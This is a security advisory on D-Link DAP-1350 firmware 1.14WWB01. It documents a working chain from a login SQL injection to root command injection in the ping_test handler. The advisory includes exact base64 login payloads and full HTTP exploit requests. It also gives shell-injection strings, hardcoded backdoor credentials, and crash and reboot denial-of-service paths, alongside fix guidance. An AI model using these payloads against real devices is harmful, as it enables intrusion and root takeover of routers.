# D-Link DAP-1350 A1 FW 1.14WWB01 - SQL Injection Login Bypass Chained to ping_test Command Injection Executing as Root

## 1. Overview

### Overview of the finding

The D-Link DAP-1350 is a pocket router with a 3G/WiFi uplink that also works as a range extender. Its
management plane is a lighttpd server running with no privilege drop, and every request that is not a
static file is handed to one binary: `/usr/bin/my_cgi.cgi`, a 157KB ELF that ships fully symbolized. That
symbol table is why this advisory can name functions instead of describing offsets, and it is why the chain
below is reconstructible by anyone holding the vendor package.

The finding is a two-request chain. The first request is `request=login`. The login handler `do_login()`
base64-decodes the submitted user name and password and drops both into one SQL statement by `sprintf()`,
unescaped. Because the user name is interpolated inside a quoted literal, a name containing a quote and a
comment introducer ends the literal and discards the rest of the statement, so the password predicate never
runs. The handler, believing the login succeeded, inserts a session row keyed to the requesting address.
The second request is `request=ping_test`. With that session row present, the session gate opens, the
dispatch chain selects the ping handler, and the handler builds a shell command by `sprintf()`ing the raw
`ip_addr` form value into `ping -c 1 %s > /tmp/ping_result.log` before calling `system()`. The buffer is 80
bytes; the value can be 601 bytes; the only transformation applied to the value is URL decoding, which
removes nothing that matters. A semicolon therefore ends the ping argument list and starts an arbitrary
command inside the CGI process, which the image's lighttpd configuration runs as root.

The exploit is not blind. `system()` inherits the CGI's standard output, which lighttpd forwards to the HTTP
response body, so command output comes back on the wire next to the ping statistics. The recorded run shows
both: the injected `touch` created its marker file on the target, and the response body carried the
`--- 127.0.0.1 ping statistics ---` block that `ping` itself printed.

### Overview of the product, platform and web stack

The analyzed build is hardware revision A1 running firmware 1.14WWB01. The image is a Ralink RT3052 MIPS
little-endian build on uClibc. Its package structure matters for reproducing the work: an IMG header tagged
`RT3052-AP-DAP1350WW-3`, an LZMA-compressed uImage kernel at 0x40, and a squashfs 3.0 filesystem carrying
the swapped `shsq` signature at 0x110040, which is why carving the filesystem needs a squashfs-3-capable
reader rather than the stock tools. The extracted rootfs is roughly 14MB across 224 files, and its web
assets arrive as `/mnt/www.tgz`, unpacking to `www/{rt,ap,apc,js,css,images,xml}` - three UI shapes for the
three deployment modes the same firmware supports.

The runtime arrangement is small and completely readable from the image:

```
lighttpd (runs as root, no privilege drop)
|- GET handling: only the /version.txt alias reaches the CGI; everything else is static
|- alias.url: /HNAP1/  /HNAP1  /router_info.xml  /post_login.xml  /version.txt  -> /www/my_cgi.cgi
|- cgi.assign ".cgi" -> /www/my_cgi.cgi   (a self-executing ELF, no shell wrapper)
```

Because `cgi.assign` maps the extension straight at the ELF, there is no interpreter between lighttpd and
the handler, and the environment the handler sees is the environment lighttpd creates. The handler's
`main()` at 0x40a698 is about 9.6KB of code and begins with a method check: a GET is rejected unless the
request is the `/version.txt` alias, and a POST continues into the request parser.

The device's state lives in sqlite3. `get_packet_mode()` reads the deployment mode and picks one of
`/etc/ap.db`, `/etc/apc.db` or `/etc/rt.db` as the configuration database, while the session table
`login_info(login_ip, login_time, login_level)` lives in `/etc/user.db`. The credential row in the factory
configuration database is `admin` with an empty password at level 1, and `graph_auth` is '0', meaning the
login CAPTCHA is disabled out of the box. Both of those facts are stated here because they bound how much
the chain depends on the injection: on a device nobody has hardened, the login step is unnecessary, and the
SQL injection is what keeps the chain working on a device whose password has been changed.

### Overview of the authentication model as shipped

There is one authentication mechanism, and it is worth describing precisely because the whole severity of
this finding rests on it. `main()` accepts a request in exactly two ways. Either the requested action is one
of a twelve-entry whitelist - `login`, `show_message`, `reboot`, `logout`, `fw_ver`, `hw_ver`,
`check_station_status`, `create_auth_pic`, `get_router_ip`, `get_device_name`, `no_auth`, `language` - or
`update_login_time()` at 0x40d20c finds a row in `login_info` whose `login_ip` equals the requester's
address and whose `login_time` has not expired. Anything else is redirected to the login page. The session
window is a sliding 180 seconds, implemented as a compare against 0xb4 in `check_expire_time`, and it is
bound to the client address rather than to a cookie or a token, so a session row stolen from one address is
useless from another.

That model has two consequences the chain exploits. First, the only way into the session table is the login
handler, so whatever the login handler accepts is the authentication boundary in its entirety. Second, the
address binding means the injection does not need to steal anybody's session: it can mint one for the
attacker's own address, which is exactly what happens.

### Overview of public-record independence

The entry step of this chain is known, and saying so plainly is part of the disclosure. CVE-2014-3872
records multiple SQL injections in the DAP-1350 RevA management login page for firmware up to 1.14, and
this build is inside that range. The advisory therefore treats the login SQL injection as an n-day class
and makes no novelty claim about it.

The sink is a different matter. Public searches combining the product with the handler name
(`my_cgi.cgi`), the action (`ping_test`, `ping_test_ap`) and the transport returned no matching record, and
the two nearest relatives in the public corpus are different products with different handler stacks: the
DIR-655/DIR-866L `apply_sec.cgi` `ping_ipaddr` newline injection tracked as CVE-2019-16920 belongs to a
different CGI generation with a token-fetch step, and the DAP-1360 `index.cgi` JSON ping injection tracked
as CVE-2020-26582 belongs to a different response framework. Neither shares this binary, this dispatch
model or this parser. The new material in this advisory is therefore the `ping_test`/`ping_test_ap`
`system()` injection and the pre-authentication parser overflow that sits in front of the same dispatch
chain; no identifier has been assigned to either.

### Overview of the verification boundary

Verification was a full-stack execution of the device's own binaries under emulation, not a physical unit.
The rootfs was run under qemu-mipsel 10.0.13 in user mode with binfmt registration, inside `unshare -n` for
network isolation and a chroot for filesystem isolation. Inside that chroot ran the firmware's lighttpd
with mod_alias and mod_cgi, the firmware's `/usr/bin/my_cgi.cgi`, the firmware's sqlite databases and the
firmware's busybox `sh` and `ping`. Requests were ordinary HTTP POSTs against that server, and markers were
written only inside the chroot's `/tmp`. The record is explicit that no physical DAP-1350 was driven and
that the root identity comes from the image's lighttpd configuration, which performs no privilege drop.
Section 9 keeps the evidence and its limits separated.

## 2. Vulnerability Summary

### Vulnerability Summary table

| Item | Value established by this research |
|---|---|
| Vendor | D-Link |
| Product | DAP-1350 3G/WiFi pocket router and range extender |
| Version analyzed | hardware revision A1, firmware 1.14WWB01 |
| Platform | Ralink RT3052, MIPS little-endian, uClibc |
| Web stack | lighttpd (root, no privilege drop) plus `/usr/bin/my_cgi.cgi`, 157KB, fully symbolized |
| Entry point | `POST /my_cgi.cgi` with `request=login` |
| Login handler | `do_login()` at 0x40d5f8 |
| Injection | raw `sprintf()` into `select level from user where user_name='%s' and user_pwd='%s'` |
| Session store | `login_info(login_ip, login_time, login_level)` in `/etc/user.db` |
| Pivot | `POST /my_cgi.cgi` with `request=ping_test` |
| Sink handlers | `ping_test_ap()` at 0x41ab24, `ping_test()` at 0x41a810 |
| Command buffer | 80 bytes, `sprintf()` from a 601-byte value slot |
| Execution interfaces | `system()` in both handlers, plus `popen("ping -c 1 %s |grep ttl")` in router mode |
| Sanitization | URL decoding only (`replace_special_char()` at 0x404d58) |
| Breakout tested | `;`, backtick pair, `$( )` |
| Executing identity | root, per the image's lighttpd configuration |
| Session gate | `login_info` row matching `REMOTE_ADDR`, 180-second sliding window |
| Primary CWE | CWE-78 |
| Chain-head CWE | CWE-89 |

### Vulnerability Summary mechanics

The two handlers that carry the chain read, in the decompiled form the record reconstructs, as follows:

```c
/* login: the authentication boundary is a string format */
int do_login(entries) {
    b64_decode(entries[1].value /* user_name */, name, 0x1e);   /* 30-byte cap */
    b64_decode(entries[2].value /* user_pwd  */, pass, 0x1e);
    sprintf(sql, "select level from user where user_name='%s' and user_pwd='%s'", name, pass);
    exec_sql(my_db, sql, result);            /* no escaping, no parameter binding */
    /* on "success": INSERT INTO login_info (login_ip, login_time, login_level) */
}

/* ping, access-point mode (router mode is the same shape plus a popen) */
void ping_test_ap(entries) {
    sprintf(cmd /* sp+0x18, 80 bytes */, "ping -c 1 %s > %s",
            entries[1].value /* ip_addr, raw, up to 601 bytes */, "/tmp/ping_result.log");
    system(cmd);                             /* executed by /bin/sh -c */
    /* parse /tmp/ping_result.log -> <ping_result>0|1|2|3</ping_result>, then unlink */
}
```

Three details carry the finding. The login statement is assembled by a format string from decoded request
data, so the SQL parser sees whatever the attacker's base64 content decodes to. The ping command is
assembled the same way, so the shell sees whatever the URL decoder leaves behind, which is everything. And
the destination for that second assembly is 80 bytes, while its input is 601 bytes, which means the same
handler has a stack overflow on the path immediately after the injection.

### Vulnerability Summary preconditions

The chain needs four conditions, all of which hold on an unmodified device and two of which an
administrator can close:

- The deployment mode selects one of the two ping handlers. Access-point mode (mode 0) reaches
  `ping_test_ap()`; the other modes reach `ping_test()`. Both are vulnerable, so mode selection changes the
  request's target but not the outcome.
- The CAPTCHA gate is disabled. `check_graphical_number()` runs only when the `graph_auth` row in the
  configuration database reads '1', and the factory value is '0'. An administrator who enables it makes the
  login fail closed, and the SQL injection no longer suffices on its own.
- The attacker can reach the management plane. The record's network note is that remote management is off
  by default, so the default attack surface is the LAN side; the wide-area side requires an operator to
  enable the remote management port that the device reports as 8080.
- The session survives long enough for the second request. With a 180-second sliding window and address
  binding, that is not a constraint on a scripted exploit, but it is a constraint on a human one.

## 3. Authentication Boundary

### Authentication Boundary - the gate as implemented

The gate is a single `if` in `main()`, evaluated after the request body has already been parsed and before
any named handler runs. Its two accepting branches are the action whitelist and `update_login_time()`. The
whitelist is worth reading carefully, because it is the part of the surface that needs no session at all:
twelve actions are named, and the record's dynamic matrix shows that only `login`, `show_message`,
`reboot`, `logout` and `language` produce substantive pre-authentication behaviour - the remainder answer
with `redirect_page=back`, which is a pass-through with no useful output. `show_message` alone returns a
twenty-field network status document, including the LAN address, the WAN address, the remote management
port and a `<return_page>` value that echoes the hardcoded backdoor token `cameo_sw5`. `reboot` alone reaches
`reboot_system()` and its `send_manager_signal(0x32)`.

### Authentication Boundary - what the chain removes, and what it does not touch

The chain does not defeat the gate by finding a hole in it. It defeats the gate by taking the one action the
gate exists to protect - `login` - and making that action succeed without a valid credential. The gate then
behaves exactly as designed: it finds a `login_info` row for the attacker's address and lets the second
request through. This is the reason the vector's Privileges Required is None, and it is the reason the
record's counter-test matters: `ping_test` sent without a session row returns `redirect_page login`, so the
handler is genuinely behind the gate and the injection is what puts the attacker in front of it.

What the chain does not touch is equally important for scoping a fix. It does not attack the address
binding, it does not forge a cookie, it does not need to know the administrator password, and it does not
depend on the factory default credential. Changing the administrative password closes nothing. Only fixing
the statement construction or enabling the CAPTCHA closes the entry.

### Authentication Boundary - the whitelist that opens before the gate

Because the whitelist is evaluated before the session lookup, it is a second, independent boundary, and the
record treats it as part of the same product entry. Two of its members are directly useful to an attacker
with no session: `show_message` is an unauthenticated information disclosure of the device's addressing and
its remote management port, and `reboot` is an unauthenticated denial of service that answers
`<result>ok</result>` when it fires. Neither is a step in this chain, and neither contributes to its score.
They are named here because a reader who tests the device after a partial patch will find them and should
know they were recorded rather than missed.

## 4. Attack Surface

### Attack Surface - the web stack and its dispatch model

The reachable surface is the CGI binary plus five lighttpd aliases pointing at it. There is no second daemon
serving management traffic, no FastCGI process pool and no framework between the socket and the code. The
handler's own request model is a flat array of name/value pairs: `get_input_entries()` at 0x404f28 walks the
POST body and writes each pair into an array at `auStack_2e7d0` sized 0x2e5cc bytes, with entries on a 0x279
stride - a 32-byte name and a 601-byte value - copied character by character. `request` is then compared
against roughly sixty action strings in a strcmp chain, and the matching handler is called with the entry
array as its argument.

Two structural properties of that design are what make this finding reachable. The parser runs before the
gate, so the array that handler code consumes is built from unauthenticated input on every request. And the
handlers address their parameters positionally - `entries[1].value`, not a named lookup - which means the
field name in the request is irrelevant to the sink and only the order of fields matters.

### Attack Surface - the parser that runs before the gate

`get_input_entries()` is worth its own paragraph because it is the second vulnerability in this package. It
performs no bounds check on the number of entries, no bounds check on the name length and no bounds check on
the value length; it copies until the body ends. The array it writes into is a stack object in `main()`, and
the record's bisection placed the entry-count threshold between 300 and 305, with 450 entries - about 285KB
of body - producing a reproducible crash. The lighttpd maximum request size in the image is 6000000 bytes,
so the overflow budget is large. Because lighttpd stays resident and forks a CGI per request, the crash is
repeatable indefinitely: an unauthenticated denial of service with no state and no credential. The record is
explicit that this was confirmed at crash level and not weaponized, and this advisory claims nothing beyond
the crash.

### Attack Surface - components that narrowed out

Two candidates were eliminated during the audit and are recorded as exclusions rather than omissions.
`do_diagnostic` builds XML without any shell involvement, so it is not a sink. The binary imports no
`execl*` or `execv*` symbols at all, so there is no argument-vector execution path anywhere in this handler
to contrast with the `system()` sites - every command in this binary goes through a shell.

## 5. Sink Identification

### Sink Identification - the two ping constructions

The dispatch selects between two handlers on deployment mode, and the record describes them as the same
defect in two shapes. Both take `entries[1].value` as the host, both interpolate it unquoted into a command
string, and both execute the result through a shell:

```c
/* access-point mode */
sprintf(buf_80, "ping -c 1 %s > %s", entries[1].value, "/tmp/ping_result.log");
system(buf_80);

/* router mode: the same construction, executed twice */
sprintf(buf_n, "ping -c 1 %s > %s", entries[1].value, "/tmp/ping_result.log");
system(buf_n);                                /* first execution */
sprintf(buf_n, "ping -c 1 %s |grep ttl", entries[1].value);
popen(buf_n, "r");                            /* the same value, a second parse */
```

The command buffer is 80 bytes, which bounds how much text the construction can hold, but the record's
measurements put the practical injection limit at roughly 330 bytes and the crash threshold at roughly 346
bytes: the buffer is overrun well before the stack frame is, so a payload longer than the buffer still
executes and only a much longer one turns the request into a crash. Length is therefore a comfort margin,
not a control. The payload the record used, `127.0.0.1;touch /tmp/PW_HTTP_E2E;`, is 33 bytes and fits
inside the buffer outright.

### Sink Identification - the URL decoder is not a control

Every value in the entry array passes `replace_special_char()` at 0x404d58 before a handler sees it. The
name suggests sanitization; the code is a URL decoder, nothing more. Its `%XX` table covers twenty-five
escapes and the decoded set includes the double quote, the space, the hash, the dollar sign, the ampersand,
the plus, the comma, the slash, the colon, the semicolon, the angle brackets, the equals sign, the question
mark, the at sign, the brackets, the backslash, the caret, the backtick, the braces, the pipe, the tilde and
the percent sign itself. There is no reject list, no escaping step and no length check inside it. In
practice that means both encodings work: a raw `;` and a `%3b` arrive at the handler identically, which is
why the PoC can send the payload without encoding it at all.

### Sink Identification - execution identity

The command executes as the CGI process, and the CGI process is whatever lighttpd made it. The image's
lighttpd configuration starts the server as root and contains no privilege-drop step before `cgi.assign`
runs the handler, so the CGI is root. The record's dynamic evidence for the execution itself is the marker
file the injected `touch` created inside the chroot, plus the ping statistics that appeared in the HTTP
response body - both of which prove the command ran inside the CGI, not beside it. The root attribution is
read from the configuration artifact and from the marker's ownership on the emulated filesystem; the record
does not claim a uid read-back from physical hardware, and neither does this advisory.

### Sink Identification - the same-root-cause neighbourhood

The record's second-pass analysis folded several sibling constructions into the same product entry because
they share the pattern - form value in, unquoted shell string out, session-gated execution. The two that
matter most are `send_telnet_cmd()` behind `action=admin_webtelnet`, whose
`system("<entries[1].value> > /tmp/tmp_send_result")` gives arbitrary command execution with a line-by-line
output channel read back from that file, and `admin_telnet_setting()` at 0x41a630, whose
`system("/usr/sbin/telnetd -l /bin/sh > /dev/null &")` starts a root shell on port 23. The second is reached
through `admin_login()` at 0x41a290, which compares two posted field names against the literal strings
`cameo_sw5` and `superman`, writes `/var/check`, and lets `admin_onload_init` unlock the administrative page.
That is a hardcoded credential path which needs no database and no base64, and the pre-authentication
`show_message` response advertises it by echoing `cameo_sw5` in its `<return_page>` field. The DDNS status
paths add two more `sprintf`-into-`system` constructions of the same shape (`ping -c 1 %s >
/var/tmp/ddns_check_wan` and `ping -c 1 %s > /var/etc/ddns_check.txt`). None of these is part of the scored
chain; all of them are in the same binary, behind the same gate, and a patch that fixes only `ping_test`
leaves them live.

## 6. Source Identification

### Source Identification - the field, its index and its size

The source is the second form field of the POST body. The record states this precisely, because a natural
first guess is that the action name itself is the injectable parameter: the sink reads `entries[1].value`,
the value of whichever field arrives second, and the field's name is arbitrary. The action name is not a
carrier - `request` is compared with `strcmp` and only exact matches dispatch, which the record verified
dynamically by sending a request value designed to carry a payload and watching it fail to dispatch.

The value slot is 601 bytes, and the array stride is 0x279 (32 bytes of name plus 601 of value, rounded to
that stride). The 601-byte width is what makes the injection comfortable and what makes the 80-byte
destination so obviously wrong.

### Source Identification - the client-side filter

The product does contain a character filter, and it is in the wrong place. The bundled JavaScript that
builds the ping form rejects `#`, `(`, `)`. That check runs in the browser, so it affects a browsing
administrator and nothing else; the server performs no equivalent test. The record's three-form test is the
proof: the semicolon, the backtick pair and the `$( )` form all executed, and the last two are built from a
character the client filter does not mention.

### Source Identification - what a payload must respect

A working payload must satisfy four constraints, and only one of them is a real obstacle for a script:

- The value must fit the 80-byte command buffer. The record puts the practical injection limit at roughly
  330 bytes and the overflow threshold at roughly 346 bytes, so anything past the first figure risks
  crashing the handler before `system()` returns.
- The login payload must fit the 30-byte base64 decode cap of `do_login()`. The recorded pair is nine bytes
  and nine bytes, so the cap is not binding.
- The request must reach the right handler for the device's mode, which means knowing whether the device is
  in access-point mode or one of the others; both handlers are injectable, so this affects only which
  response format comes back.
- The session must exist and must belong to the attacker's address. On a device with the factory credential
  it can be created without the injection at all; on a device with a changed password the injection is the
  only path.

## 7. Data Flow

### Data Flow - end to end

```
attacker
  |
  | POST /my_cgi.cgi   request=login&user_name=YWRtaW4nLS0g&user_pwd=JyBvciAnJz0n
  v
lighttpd (root)  --cgi.assign"-->  /www/my_cgi.cgi
  |
  | get_packet_mode() -> /etc/rt.db
  | get_input_entries(): body -> entry array, stride 0x279, value URL-decoded
  | main() step 5: action "login" is on the whitelist -> do_login()
  v
do_login(): b64_decode -> "admin'-- " and "' or ''='"
  |
  | sprintf: select level from user where user_name='admin'-- ' and user_pwd='' or ''=''
  | exec_sql() -> one row -> add_login_user()
  v
login_info: ('<attacker address>', <session time>, '1')
  |
  | POST /my_cgi.cgi   request=ping_test&ip_addr=127.0.0.1;touch /tmp/PW_HTTP_E2E;
  v
main() step 5: update_login_time(REMOTE_ADDR) finds the row -> gate passes
  |
  | strcmp dispatch -> mode 0 ? ping_test_ap() : ping_test()
  v
sprintf(80-byte buf, "ping -c 1 127.0.0.1;touch /tmp/PW_HTTP_E2E; > /tmp/ping_result.log")
system() -> /bin/sh -c -> ping runs, touch runs, stdout returns to the CGI
  v
HTTP response body: ping statistics + injected command output
```

### Data Flow - properties worth naming

Four properties of that flow deserve names because each of them is a place a fix has to go. The value is
decoded but not filtered, so the shell metacharacter set survives the only processing step in the path. The
value is interpolated into a format string rather than passed as an argument, so quoting is absent and the
shell, not the ping program, decides where the argument ends. The destination buffer is smaller than the
source, so the same path has a memory-safety defect that a pure input-validation fix would not address. And
the output of the executed command is returned to the client, so the exploit does not need an out-of-band
channel to be useful.

## 8. Exploit Construction

### Exploit Construction - request shape

The PoC shipped with this advisory is `exploit/dlink_dap1350_sqli_ping_poc.py`. It is a standard-library
only client with two functions and a `main()`, taking `--target` and `--port` plus a `--marker` path, and it
sends exactly two requests:

```http
POST /my_cgi.cgi HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded
Content-Length: <n>
Connection: close

request=login&user_name=YWRtaW4nLS0g&user_pwd=JyBvciAnJz0n
```

```http
POST /my_cgi.cgi HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded
Content-Length: <n>
Connection: close

request=ping_test&ip_addr=127.0.0.1;touch /tmp/<marker>;
```

The first response is checked for `redirect_page` and the value is reported; a `login` value means the
device refused the session, which in practice means the CAPTCHA was enabled. The second response is checked
for `ping_result`, and its first 400 bytes are printed so the operator can see whether ping statistics and
command output came back.

### Exploit Construction - why the base64 budget is not a problem

`do_login()` decodes into a 30-byte buffer, which sounds like a tight budget for an injection. It is not,
because the injection does not need to carry a query. `admin'-- ` is nine bytes: it closes the literal,
starts a comment and discards everything after it, so the statement reduces to a level lookup for `admin`,
which returns the level-1 row the factory database holds. The alternate recorded payload `' or ''='
makes the predicate tautologically true instead of truncating it, and is useful when the user name is not
known. Both fit the cap with room to spare, and both are sent base64-encoded because that is what the
handler decodes.

### Exploit Construction - what the PoC deliberately does not do

- It does not brute-force, guess or collect a credential. The login step is the injection, and the marker
  path is supplied by the operator.
- It does not accept an arbitrary command. The only action it performs on the target is creating one marker
  file with `touch`, which keeps the tool's default behaviour non-destructive by construction rather than by
  convention.
- It performs one login and one injection, prints the raw response bytes it receives, and stops. It does not
  interpret device state, install persistence, open a reverse channel or stage a second payload.
- Its default target is `192.0.2.10`, an address in the documentation range, so an unconfigured invocation
  cannot reach a real device.

## 9. Dynamic Verification

### Dynamic Verification - environment and method, stated exactly

| Element | Value |
|---|---|
| Verification method | the device's own firmware binaries executed as a full stack under user-mode emulation |
| Emulator | qemu-mipsel 10.0.13 user mode with binfmt registration |
| Isolation | `unshare -n` for the network namespace and a chroot for the filesystem |
| Stack under test | firmware lighttpd (mod_alias, mod_cgi), `/usr/bin/my_cgi.cgi`, sqlite `login_info` and `user` tables, busybox `sh` and `ping` |
| Session starting state | `login_info` emptied with the host's sqlite3 module, reproducing the factory-untouched device |
| Observation channel | marker files inside the chroot's `/tmp`, plus the HTTP response body |
| Not performed | no physical DAP-1350 was driven; no live request was sent to device hardware |

The emulator choice is part of the method because the first attempt failed. The initial harness used qemu
7.2 for mipsel and every binary in this image died at loader level with SIGBUS, including busybox `echo`.
The stack became usable only after moving to the Debian trixie qemu-user 10.0.13 build, registered through
`/etc/binfmt.d/qemu-mipsel.conf`, with the interpreter placed both on the host and inside the chroot. That
detail is recorded because a reader reproducing this work on the older emulator will otherwise conclude that
the firmware is broken rather than the harness.

### Dynamic Verification - the HTTP round trip

The recorded run, from an emptied session table, produced this output. It is reproduced as recorded, with
the ping statistics and the injected marker both present:

```
== run exploit 02 (HTTP E2E) ==
[*] step 1/2: login (sqli) ...
    HTTP: HTTP/1.1 200 OK | redirect_page=default
[*] step 2/2: ping_test injection: 127.0.0.1;touch /tmp/PW_HTTP_E2E;
    HTTP: HTTP/1.1 200 OK
    response body (first 400B):
84
--- 127.0.0.1 ping statistics ---
1 packets transmitted, 1 packets received, 0% packet loss
round-trip min/avg/max = 0.4/0.4/0.4 ms

58
Content-type: text/xml

<?xml version="1.0"?><root><ping_result>2</ping_result></root>
0

[+] ping_test executed through system(); injected command ran as root before/after ping output
[+] verify out-of-band: `touch /tmp/PW_HTTP_E2E` effect on target (marker file or callback)
*** HTTP-LEVEL FULL E2E RCE CONFIRMED: PW_HTTP_E2E created ***
```

Three readings of that transcript matter. `redirect_page=default` after the login request is the accepted
state, not the refused one - the refusal path returns `login`. The `--- 127.0.0.1 ping statistics ---` block
in the response body is `ping`'s own output arriving through `system()`'s stdout, which proves the command
ran inside the CGI process rather than being queued somewhere. And the marker file `PW_HTTP_E2E` existed on
the target afterwards, which proves the injected `touch` ran as part of the same shell invocation.

### Dynamic Verification - the three metacharacter forms

A second harness drove the handler directly, with a session row already present, to separate the injection
from the login step and to test each metacharacter class independently:

```
benign    -> <ping_result>0</ping_result>          (ping 127.0.0.1 succeeded, harness network intact)
semicolon -> *** RCE MARKER EXECUTED: PW_SEMI      (ip_addr=127.0.0.1;touch /tmp/PW_SEMI;)
backtick  -> *** RCE MARKER EXECUTED: PW_BT        (ip_addr=9`touch /tmp/PW_BT`9)
subst     -> *** RCE MARKER EXECUTED: PW_SUBST     (ip_addr=9$(touch /tmp/PW_SUBST)9)
```

The benign line is the load-bearing negative: the same code path, the same handler and the same response
format, with an ordinary host value, produced no marker. The backtick and substitution forms are important
independently of the semicolon, because they show that the product's client-side filter - which blocks `#`,
`(` and `)` - is not the only thing standing between a browser and code execution, and that the server-side
path has no filter at all.

### Dynamic Verification - the session table as independent evidence

The most useful evidence in the record is table-level rather than process-level, because it does not depend
on tracing or on the emulator's internals:

```
login_info emptied: []                                   <- empty table before the attack
user_b64=YWRtaW4nLS0g pwd_b64=JyBvciAnJz0n
<redirect_page>default</redirect_page> <-sqli-login      <- login accepted
login_info AFTER sqli login: [('127.0.0.1', 1788794403, '1')]   <- session row appeared
*** FULL UNAUTH E2E RCE CONFIRMED: PW_E2E created ***
```

The table was empty, the login request was sent, and a row for the requesting address at level 1 appeared.
Nothing else in the run could have written that row, so the injection's effect on the authentication
boundary is established independently of the marker. The same run then reached the marker, which is the
chain: state first, execution second.

### Dynamic Verification - the second vulnerability, as far as it was taken

The pre-authentication parser overflow was confirmed at crash level only. Posting 450 entries - about
285KB, against a 190KB entry array in `main()` - produced:

```
POST 450-entry form (285KB > main 190KB entry array) ->
qemu: uncaught target signal 11 (Segmentation fault) - core dumped   (rc=139)
```

Because `get_input_entries()` runs before the session gate, that request carried no credential. The record
states plainly that this was not weaponized, and this advisory does not present it as an exploit primitive -
only as an unauthenticated crash that any patch to the parser must also close.

### Dynamic Verification - negatives, stated

- The verification ran on emulated hardware, not on a physical DAP-1350. The binaries, the sqlite databases
  and the shell are the firmware's own, so the logic is the device's logic, but nvram behaviour and the
  physical network path were not exercised.
- The wide-area reachability of the ping sink was not measured. The record notes that it depends on the
  remote management port being enabled, and the LAN-side path is reachable in the default configuration.
- The stack-overflow primitives - the parser overflow and the 80-byte ping buffer - were not turned into
  control-flow hijacks. Only the crash was recorded.
- Firmware builds other than 1.14WWB01 and hardware revisions other than A1 were not analyzed, so no
  statement is made about them.

## 10. Reachability and Security Impact

### Reachability - network position

The service is the device's management plane, and the record's position on it is specific: remote
management is disabled by default, so the default exposure is the LAN side, where every station the device
admits - including every wireless client - can reach the CGI. The wide-area case requires an operator to
enable the remote management port, which the device's own `show_message` status output reports as 8080.

The published vector scores the chain at the network class because the entry point is an IP-addressed HTTP
service and nothing in the chain is position-dependent: the same two POSTs work from any address that can
reach the plane. The adjacent-network reading is the conservative variant for default deployments and is
recorded with its own arithmetic - `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = 8.8 - together with the
reason it is not the headline: it measures a default exposure posture rather than the class of the vector,
and an attacker arriving over the wide-area side loses nothing once the plane answers there.

### Reachability - impact in concrete terms

Root on this device means root on the box that terminates the network the device serves. Concretely: the
configuration databases yield the wireless credentials, the administrative credential and the WAN
parameters; the shell yields every readable file in the firmware; the routing and DNS configuration yields
traffic control for every client behind the device; and the writable filesystem yields persistence in the
form of startup hooks and scheduled tasks, to the extent the filesystem allows. Availability is a separate,
cheaper capability: `reboot` needs no session at all, the parser overflow needs no session at all, and the
ping buffer overflows on any long value.

The chain also changes what a compromised management password means. Without this finding, an attacker
holding the administrator credential gets a settings interface. With it, the same attacker gets a shell
without needing the credential in the first place - so rotating the password reduces the population of
devices exposed through the front door while leaving the side door open.

## 11. Fix Recommendations

1. Parameterize the login query. Bind the decoded user name and password as statement parameters, so the SQL
   parser never sees request data as syntax. The 30-byte decode cap is a buffer size, not a security
   control, and it does not prevent the payload used here.
2. Execute `ping` with an argument vector. `execv`-family calls with `{"ping", "-c", "1", host, NULL}` and an
   `inet_aton()`-style address validation remove the shell from the path entirely, and the same change
   applies to the `popen()` construction in `ping_test()` and to the two DDNS ping constructions. The image
   imports no `exec*` symbols today, which is itself the finding: everything runs through a shell.
3. Bound the form parser. `get_input_entries()` needs a maximum entry count checked against the array size,
   plus a name limit and a value limit enforced at copy time. Because the parser runs ahead of the session
   gate, every request body is unauthenticated input to it.
4. Harden the shipped default. Enable the `graph_auth` CAPTCHA in the factory database instead of disabling
   it, and force an administrative password change on first access rather than shipping an empty password.
   Both changes reduce the population for which the injection is the only path to a session.
5. Drop web privileges. The image's lighttpd performs no privilege drop, so the CGI runs as root and every
   defect in it lands as root. A dedicated unprivileged identity for the web stack does not fix this
   injection, but it caps the blast radius of this class of defect for the life of the product.
6. Close the same-root-cause family in the same release. Replace `send_telnet_cmd()`'s arbitrary-value
   `system()` with a fixed command set; delete the `cameo_sw5`/`superman` field-name comparison, the
   `/var/check` write and the `admin_telnet_setting()` telnetd launch; and put the firmware-upgrade handlers
   behind the session gate with a cryptographic signature check instead of a `strcmp` on a header string
   plus a checksum that can be recomputed.
7. Audit the binary's remaining `sprintf`-into-`system` sites as a class rather than as individual bugs. The
   constructions in this advisory were found by enumerating that pattern; the next firmware revision will
   contain more of them unless the build enforces an argument-array rule.
8. For operators until a patch exists: keep the management interface off any wide-area interface, leave
   remote management disabled, change the administrative password from its factory value, and treat an
   unexpected `ping_test`, `show_message` or `admin_webtelnet` request in the device's logs as a
   code-execution indicator.

## 12. CWE

### CWE - classification rationale

- CWE-78 (Improper Neutralization of Special Elements used in an OS Command) is the primary class, because
  the chain's payload-bearing step is a request value interpolated into a shell command line and executed
  through `system()`. The unquoted `%s` in `ping -c 1 %s > ...`, the shell's second parse and the
  metacharacter breakout are the class definition, not an analogy to it.
- CWE-89 (Improper Neutralization of Special Elements used in an SQL Command) is the chain head, and it is
  reported as such rather than as a footnote: without it the second step is unreachable on a device whose
  password has been changed. The advisory's primary class is CWE-78 because the impact-bearing execution is
  the command injection; the entry is CWE-89 because that is how the authentication boundary is crossed.
- CWE-306 (Missing Authentication for Critical Function) was recorded for the same chain and is best read as
  a description of the effective state rather than of the code path: the device does authenticate the ping
  action, and the chain obtains a session by defeating the login instead of skipping it. It is named so that
  a reader does not conclude the gate was absent.
- Not applied: CWE-20 is not claimed as a co-equal class here, because the specific neutralization failures
  are already named by CWE-89 and CWE-78 and the generic parent adds no remediation guidance. CWE-88
  (argument injection) does not fit, because the value is interpolated into the command string rather than
  appended as an argument word. The stack overflows recorded alongside this chain - the parser array and the
  80-byte ping buffer - are memory-safety defects of a different class, are treated as separate findings,
  and contribute nothing to the vector above.

---

Written by the 0day Rubbish Research Team.
